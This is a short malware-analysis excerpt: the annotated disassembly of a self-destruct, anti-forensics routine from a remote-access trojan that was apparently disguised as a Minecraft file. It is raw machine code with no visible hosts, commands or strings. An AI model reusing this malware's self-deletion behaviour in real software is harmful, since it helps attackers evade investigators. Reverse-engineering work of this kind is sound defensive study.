; ============================================================
; FUNCTION: main.selfDestruct
; PURPOSE:  self-destruction / anti-forensics cleanup
; SOURCE:   minecraft.DONOTRUN (agent77/DIDY RAT)
; ADDR:     0x140590400 - 0x1405904c0
; NOTE:     disassembly excerpt for ANALYSIS ONLY.
;           this is NOT a runnable program. do not run it.
; ============================================================

Disassembly of section .text:

0000000140590400 <.text+0x58f400>:
   140590400:	49 3b 66 10          	cmp    0x10(%r14),%rsp
   140590404:	0f 86 a6 00 00 00    	jbe    0x1405904b0
   14059040a:	55                   	push   %rbp
   14059040b:	48 89 e5             	mov    %rsp,%rbp
   14059040e:	48 83 ec 48          	sub    $0x48,%rsp
   140590412:	e8 29 a5 f5 ff       	call   0x1404ea940
   140590417:	e8 84 15 fb ff       	call   0x1405419a0
   14059041c:	0f 1f 40 00          	nopl   0x0(%rax)
   140590420:	e8 db fb ff ff       	call   0x140590000
   140590425:	90                   	nop
   140590426:	e8 b5 c0 ff ff       	call   0x14058c4e0
   14059042b:	48 89 44 24 40       	mov    %rax,0x40(%rsp)
   140590430:	48 89 5c 24 38       	mov    %rbx,0x38(%rsp)
   140590435:	b9 7d 00 00 00       	mov    $0x7d,%ecx
   14059043a:	48 89 c7             	mov    %rax,%rdi
   14059043d:	48 89 de             	mov    %rbx,%rsi
   140590440:	4c 8d 05 cd 28 13 00 	lea    0x1328cd(%rip),%r8        # 0x1406c2d14
   140590447:	41 b9 07 00 00 00    	mov    $0x7,%r9d
   14059044d:	31 c0                	xor    %eax,%eax
   14059044f:	48 8d 1d 56 ad 15 00 	lea    0x15ad56(%rip),%rbx        # 0x1406eb1ac
   140590456:	e8 e5 66 ad ff       	call   0x140066b40
   14059045b:	0f 1f 44 00 00       	nopl   0x0(%rax,%rax,1)
   140590460:	e8 7b 6b f4 ff       	call   0x1404d6fe0
   140590465:	48 8d 05 f4 33 0d 00 	lea    0xd33f4(%rip),%rax        # 0x140663860
   14059046c:	e8 af e5 a8 ff       	call   0x14001ea20
   140590471:	48 8d 0d 48 00 00 00 	lea    0x48(%rip),%rcx        # 0x1405904c0
   140590478:	48 89 08             	mov    %rcx,(%rax)
   14059047b:	48 8b 4c 24 38       	mov    0x38(%rsp),%rcx
   140590480:	48 89 48 10          	mov    %rcx,0x10(%rax)
   140590484:	83 3d 45 51 68 00 00 	cmpl   $0x0,0x685145(%rip)        # 0x140c155d0
   14059048b:	75 07                	jne    0x140590494
   14059048d:	48 8b 4c 24 40       	mov    0x40(%rsp),%rcx
   140590492:	eb 0d                	jmp    0x1405904a1
   140590494:	e8 87 6b af ff       	call   0x140087020
   140590499:	48 8b 4c 24 40       	mov    0x40(%rsp),%rcx
   14059049e:	49 89 0b             	mov    %rcx,(%r11)
   1405904a1:	48 89 48 08          	mov    %rcx,0x8(%rax)
   1405904a5:	e8 96 0e fb ff       	call   0x140541340
   1405904aa:	48 83 c4 48          	add    $0x48,%rsp
   1405904ae:	5d                   	pop    %rbp
   1405904af:	c3                   	ret
   1405904b0:	e8 eb 4f af ff       	call   0x1400854a0
   1405904b5:	e9 46 ff ff ff       	jmp    0x140590400
   1405904ba:	cc                   	int3
   1405904bb:	cc                   	int3
   1405904bc:	cc                   	int3
   1405904bd:	cc                   	int3
   1405904be:	cc                   	int3
   1405904bf:	cc                   	int3
